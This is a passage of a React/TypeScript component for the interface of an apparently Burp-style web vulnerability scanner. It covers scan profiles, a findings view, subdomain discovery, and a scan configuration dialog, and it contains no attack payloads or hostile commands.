                    <option key={p.Name} value={p.Name} title={desc?.summary ?? p.Description}>
                      {p.Name.charAt(0).toUpperCase() + p.Name.slice(1)}
                    </option>
                  )
                })}
              </select>
              {/* Profile tooltip on hover */}
              {(() => {
                const key = (selectedProfile ?? '').toLowerCase()
                const desc = PROFILE_DESCRIPTIONS[key] ?? DEFAULT_PROFILE_DESC
                return (
                  <div className="absolute left-0 top-full mt-1 z-50 w-80 bg-burp-sidebar border border-burp-border rounded shadow-xl p-3 hidden group-hover:block pointer-events-none">
                    <div className="text-xs font-semibold text-burp-text-bright mb-1">{desc.summary}</div>
                    <div className="text-[10px] text-burp-text-muted space-y-1">
                      <div><span className="text-burp-accent">Checks: </span>{desc.checks}</div>
                      <div><span className="text-burp-accent">Speed: </span>{desc.speed}</div>
                      <div><span className="text-burp-accent">Use for: </span>{desc.use}</div>
                    </div>
                  </div>
                )
              })()}
            </div>
          </div>
        )}

        <label className="flex items-center gap-1.5 text-xs text-burp-text cursor-pointer">
          <span className="text-[10px] text-burp-text-muted">Passive:</span>
          <button
            onClick={() => togglePassiveScan(!passiveScanEnabled)}
            className={clsx(
              'px-2 py-0.5 rounded text-[10px] font-bold transition-colors',
              passiveScanEnabled
                ? 'bg-green-500/20 text-green-400 border border-green-500/30'
                : 'bg-burp-selected text-burp-text-muted border border-burp-border'
            )}
          >
            {passiveScanEnabled ? 'ON' : 'OFF'}
          </button>
        </label>

        <div className="flex-1" />

        <div className="flex items-center gap-2 text-[10px] text-burp-text-muted">
          <span>Active Scans: <span className="text-burp-text font-mono">{activeScanCount}</span></span>
          <span className="text-burp-border">│</span>
          <span>Findings: <span className="text-burp-text font-mono">{filteredFindings.length}</span>{(dismissedIds.size > 0 || dismissedCheckTypes.size > 0) ? <span className="text-burp-text-muted"> ({findings.length - filteredFindings.length} dismissed)</span> : ''}</span>
          <div className="flex items-center gap-2">
            {(dismissedIds.size > 0 || dismissedCheckTypes.size > 0) && (
              <button onClick={restoreDismissed} className="text-yellow-400 hover:text-yellow-300 text-[10px]">Restore dismissed</button>
            )}
            {findings.length > 0 && (
              <button onClick={clearFindings} className="text-red-400 hover:text-red-300 text-[10px]">Clear</button>
            )}
          </div>
        </div>

        {/* Severity filter chips */}
        <div className="flex items-center gap-0.5">
          {(['all', ...SEVERITY_ORDER] as const).map((sev) => (
            <button
              key={sev}
              onClick={() => setSeverityFilter(sev)}
              className={clsx(
                'px-2 py-0.5 rounded-full text-[10px] font-medium transition-all capitalize',
                severityFilter === sev
                  ? 'bg-burp-accent text-white'
                  : 'bg-burp-selected text-burp-text-muted hover:text-burp-text border border-burp-border'
              )}
            >
              {sev === 'all' ? `All` : `${sev} (${countBySeverity(sev)})`}
            </button>
          ))}
        </div>
      </div>

      {/* ─── Scan Queue ─── */}
      <ScanQueueTable scanQueue={scanQueue} onRemove={removeScanTask} />

      {/* ─── Statistics Bar ─── */}
      <ScanStatisticsBar findings={findings} checkCount={profiles?.reduce((acc, p) => acc + (p.Checks?.length || 0), 0) || 0} />

      {/* ─── Tab Switcher ─── */}
      <div className="flex items-center gap-2 px-2 py-1 bg-burp-bg border-b border-burp-border">
        <button
          onClick={() => setActiveTab('findings')}
          className={clsx(
            'px-4 py-1 text-xs font-semibold rounded-t transition-colors',
            activeTab === 'findings' ? 'bg-burp-sidebar text-burp-text-bright border-t-2 border-burp-accent' : 'text-burp-text-muted hover:text-burp-text'
          )}
        >
          Findings
        </button>
        <button
          onClick={() => setActiveTab('discovery')}
          className={clsx(
            'px-4 py-1 text-xs font-semibold rounded-t transition-colors flex items-center gap-1',
            activeTab === 'discovery' ? 'bg-burp-sidebar text-burp-text-bright border-t-2 border-burp-accent' : 'text-burp-text-muted hover:text-burp-text'
          )}
        >
          Discovery 
          {discoveryResults.length > 0 && <span className="bg-burp-accent/20 text-burp-accent px-1.5 py-0.5 rounded text-[10px] ml-1">{discoveryResults.length}</span>}
          {discoveryRunning && <div className="w-2 h-2 ml-1 rounded-full bg-green-400 animate-pulse" />}
        </button>
      </div>

      {/* ─── Main Content ─── */}
      <div className="flex-1 min-h-0 bg-burp-sidebar">
        {activeTab === 'findings' ? (
          <SplitPane defaultSizes={[30, 70]}>
            <div className="h-full flex flex-col">
              <div className="section-header flex items-center justify-between">
                <span>Findings — {filteredFindings.length}</span>
                {scanning && (
                  <div className="w-3 h-3 border-2 border-burp-accent border-t-transparent rounded-full animate-spin" />
                )}
              </div>
              <FindingsTree
                findings={filteredFindings}
                selectedFinding={selectedFinding}
                onSelect={setSelectedFinding}
              />
            </div>

            <div className="h-full flex flex-col">
              {selectedFinding ? (
                <FindingDetail finding={selectedFinding} onDismiss={dismissFinding} onDismissType={dismissCheckType} onEditorContextMenu={handleEditorContextMenu} />
              ) : (
                <div className="flex flex-col items-center justify-center h-full text-burp-text-muted text-xs gap-2">
                  <ScanSearch size={32} className="opacity-20" />
                  <span>Select a finding to view details</span>
                </div>
              )}
            </div>
          </SplitPane>
        ) : (
          <div className="flex flex-col h-full bg-burp-bg p-4">
            <div className="mb-4">
              <h2 className="text-sm font-bold text-burp-text-bright mb-2">Subdomain Discovery</h2>
              <div className="flex gap-2">
                <input 
                  type="text" 
                  value={discoveryInput}
                  onChange={e => setDiscoveryInput(e.target.value)}
                  placeholder="example.com" 
                  className="burp-input flex-1 text-xs px-3"
                  onKeyDown={e => e.key === 'Enter' && void startDiscovery(discoveryInput)}
                />
                <button onClick={() => void startDiscovery(discoveryInput)} disabled={discoveryRunning} className="burp-btn-accent text-xs">
                  {discoveryRunning ? 'Discovering...' : 'Start Discovery'}
                </button>
                <button onClick={clearDiscovery} className="burp-btn text-xs">Clear</button>
              </div>
            </div>
            
            <div className="flex-1 overflow-auto border border-burp-border bg-burp-sidebar rounded">
              <table className="w-full text-xs text-left">
                <thead className="bg-burp-panel sticky top-0">
                  <tr>
                    <th className="px-3 py-2 font-semibold">Subdomain</th>
                    <th className="px-3 py-2 font-semibold w-32">Actions</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-burp-border/30">
                  {discoveryResults.map((sub, i) => (
                    <tr key={i} className="hover:bg-burp-selected/40 transition-colors">
                      <td className="px-3 py-2 font-mono text-burp-text-bright">{sub}</td>
                      <td className="px-3 py-1">
                        <button 
                          onClick={() => { setScanUrlInput('https://' + sub); setShowScanModal(true) }}
                          className="burp-btn text-[10px] py-0.5 px-2 flex items-center gap-1"
                        >
                          <Search size={10} /> Scan Host
                        </button>
                      </td>
                    </tr>
                  ))}
                  {discoveryResults.length === 0 && !discoveryRunning && (
                    <tr>
                      <td colSpan={2} className="px-3 py-8 text-center text-burp-text-muted italic">No subdomains discovered yet.</td>
                    </tr>
                  )}
                </tbody>
              </table>
            </div>
          </div>
        )}
      </div>

      {/* ─── Context Menu ─── */}
      {contextMenu && (
        <ContextMenu
          x={contextMenu.x}
          y={contextMenu.y}
          items={getFindingContextItems(contextMenu.finding)}
          onClose={() => setContextMenu(null)}
        />
      )}

      {/* ─── Scan Configuration Modal ─── */}
      <Modal isOpen={showScanModal} onClose={() => setShowScanModal(false)} title="Configure Scan">
        <div className="space-y-3 max-h-[70vh] overflow-y-auto">
          <div>
            <label className="block text-xs text-burp-text-muted mb-1">Target URL</label>
            <input
              value={scanUrlInput}
              onChange={(e) => setScanUrlInput(e.target.value)}
              onKeyDown={(e) => e.key === 'Enter' && void handleScan()}
              placeholder="https://example.com"
              className="burp-input w-full text-xs"
              autoFocus
            />
          </div>

          {profiles.length > 0 && (
            <div>
              <label className="block text-xs text-burp-text-muted mb-1">Scan Profile</label>
              <select
                value={selectedProfile ?? ''}
                onChange={(e) => setSelectedProfile(e.target.value || null)}
                className="burp-input w-full text-xs"
              >
                <option value="">Default — all checks</option>
                {profiles.map((p) => (
                  <option key={p.Name} value={p.Name}>
                    {p.Name}{p.Description ? ` — ${p.Description}` : ''}
                  </option>
                ))}
              </select>
              {selectedProfile && (() => {
                const desc = PROFILE_DESCRIPTIONS[selectedProfile.toLowerCase()] ?? DEFAULT_PROFILE_DESC
                return (
                  <div className="text-[10px] text-burp-text-muted mt-1 space-y-0.5 bg-burp-sidebar border border-burp-border rounded p-2">
                    <div className="font-semibold text-burp-text-bright">{desc.summary}</div>
                    <div><span className="text-burp-accent">Checks: </span>{desc.checks}</div>
                    <div><span className="text-burp-accent">Speed: </span>{desc.speed}</div>
                    <div><span className="text-burp-accent">Use for: </span>{desc.use}</div>
                  </div>
                )
              })()}
            </div>
          )}

          <details className="group">
            <summary className="text-xs font-semibold text-burp-text-bright cursor-pointer flex items-center gap-1">
              <ChevronRight size={12} className="group-open:rotate-90 transition-transform" />
              Check Categories ({enabledCategories.length}/{allCategories.length})
            </summary>
            <div className="grid grid-cols-3 gap-1 mt-2 pl-4">
              {allCategories.map((cat) => (
                <label key={cat} className="flex items-center gap-1.5 text-xs text-burp-text cursor-pointer">
                  <input
                    type="checkbox"
                    checked={enabledCategories.includes(cat)}
                    onChange={() =>
                      setEnabledCategories((prev) =>
                        prev.includes(cat) ? prev.filter((c) => c !== cat) : [...prev, cat]
                      )
                    }
                    className="accent-burp-accent"
                  />
                  {cat}
                </label>
              ))}
            </div>
            <div className="flex gap-2 mt-2 pl-4">
              <button onClick={() => setEnabledCategories([...allCategories])} className="text-[10px] text-burp-accent hover:underline">Select All</button>
              <button onClick={() => setEnabledCategories([])} className="text-[10px] text-burp-accent hover:underline">Deselect All</button>
            </div>
          </details>

          <label className="flex items-center gap-2 text-xs text-burp-text cursor-pointer">
            <input
              type="checkbox"
              checked={extensionsEnabled}
              onChange={(e) => setExtensionsEnabled(e.target.checked)}
              className="accent-burp-accent"
            />
            Run BChecks + JS extensions during scan
          </label>

          <div className="grid grid-cols-2 gap-3">
            <div>
              <label className="block text-xs text-burp-text-muted mb-1">Concurrency</label>
              <div className="flex items-center gap-2">
                <input type="range" min={1} max={20} value={scanConcurrency} onChange={(e) => setScanConcurrency(Number(e.target.value))} className="flex-1 accent-burp-accent" />
                <span className="text-xs font-mono text-burp-text-bright w-6 text-right">{scanConcurrency}</span>
              </div>
            </div>
            <div>
              <label className="block text-xs text-burp-text-muted mb-1">Timeout (seconds)</label>
              <input type="number" min={1} max={120} value={scanTimeout} onChange={(e) => setScanTimeout(Number(e.target.value))} className="burp-input w-full text-xs" />
            </div>
          </div>

          <div className="grid grid-cols-2 gap-3">
            <label className="flex items-center gap-2 text-xs text-burp-text cursor-pointer">
              <input type="checkbox" checked={scanFollowRedirect} onChange={(e) => setScanFollowRedirect(e.target.checked)} className="accent-burp-accent" />
              Follow redirects
              {scanFollowRedirect && (
                <input type="number" min={1} max={20} value={scanMaxRedirects} onChange={(e) => setScanMaxRedirects(Number(e.target.value))} className="burp-input w-12 text-xs ml-auto" title="Max redirects" />
              )}
            </label>
            <label className="flex items-center gap-2 text-xs text-burp-text cursor-pointer">
              <input type="checkbox" checked={scanVerifyTLS} onChange={(e) => setScanVerifyTLS(e.target.checked)} className="accent-burp-accent" />
              Verify TLS certificates
            </label>
          </div>

          <button
            onClick={() => setShowAdvanced(!showAdvanced)}
            className="text-xs text-burp-accent hover:text-burp-text-bright transition-colors flex items-center gap-1"
          >
            {showAdvanced ? '▾' : '▸'} Advanced Options
          </button>

          {showAdvanced && (
            <div className="space-y-3 pl-2 border-l-2 border-burp-accent/30">
              <div>
                <label className="block text-xs text-burp-text-muted mb-1">User-Agent</label>
                <input value={scanUserAgent} onChange={(e) => setScanUserAgent(e.target.value)} className="burp-input w-full text-xs" />
              </div>
              <div>
                <label className="block text-xs text-burp-text-muted mb-1">Rate Limit (req/sec, 0 = unlimited)</label>
                <input type="number" min={0} max={100} value={scanRateLimit} onChange={(e) => setScanRateLimit(Number(e.target.value))} className="burp-input w-32 text-xs" />
              </div>
              <div>
                <label className="block text-xs text-burp-text-muted mb-1">Custom Headers (one per line, Name: Value)</label>
                <textarea
                  value={scanCustomHeaders}
                  onChange={(e) => setScanCustomHeaders(e.target.value)}
                  placeholder={"Authorization: Bearer token123\nX-Custom: value"}
                  className="burp-input w-full text-xs font-mono h-16 resize-y"
                />
              </div>
            </div>
          )}

          <div className="flex justify-end gap-2 pt-2 border-t border-burp-border">
            <button onClick={() => setShowScanModal(false)} className="burp-btn text-xs py-1.5">Cancel</button>
            <button
              onClick={() => void handleScan()}
              disabled={scanning || !scanUrlInput.trim()}
              className="burp-btn-accent text-xs py-1.5 flex items-center gap-1.5 disabled:opacity-60"
            >
              {scanning ? (
                <div className="w-3 h-3 border border-white border-t-transparent rounded-full animate-spin" />
              ) : (
                <Search size={12} />
              )}
              {selectedProfile ? `Scan (${selectedProfile})` : 'Scan'}
            </button>
          </div>
        </div>
      </Modal>
    </div>
  )
}

export default ScannerTool
